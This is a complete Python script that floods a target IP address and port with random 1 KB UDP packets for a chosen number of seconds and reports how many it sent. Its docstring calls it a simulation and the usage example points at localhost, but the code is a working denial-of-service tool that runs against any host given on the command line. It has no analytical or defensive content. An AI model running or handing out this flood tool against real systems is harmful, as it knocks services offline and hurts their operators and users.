import socket
import time
import random
import sys

"""
Simulates a UDP Flood attack by sending random bytes to a target IP and port
"""
def attack(target_ip, target_port, duration):
    # Create a raw UDP socket
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    # Generate 1KB of random bytes to use as the payload
    # Simulates "junk" traffic that consumes bandwidth
    bytes_to_send = random._urandom(1024)
    
    # Calculate the end time based on current time + duration
    timeout = time.time() + duration
    # Number of packets sent
    sent = 0

    print(f"Starting UDP Flood on {target_ip}:{target_port} for {duration} seconds...")

    # Continuously send packets until timeout
    while time.time() < timeout:
        try:
            # Send the random bytes to the target
            client.sendto(bytes_to_send, (target_ip, target_port))
            sent += 1
            
        except KeyboardInterrupt:
            print("\nAttack stopped by user.")
            break
        except Exception as e:
            print(f"Error: {e}")
            break
    
    print(f"Attack finished. Sent {sent} packets.")

if __name__ == "__main__":
    # Validate command line arguments
    if len(sys.argv) != 4:
        print("Usage: python attacker.py <Target_IP> <Port> <Duration>")
        print("Example: python attacker.py 127.0.0.1 9999 10")
        sys.exit(1)

    # Parse arguments
    target = sys.argv[1]
    port = int(sys.argv[2])
    duration = int(sys.argv[3])

    # Launch the attack simulation
    attack(target, port, duration)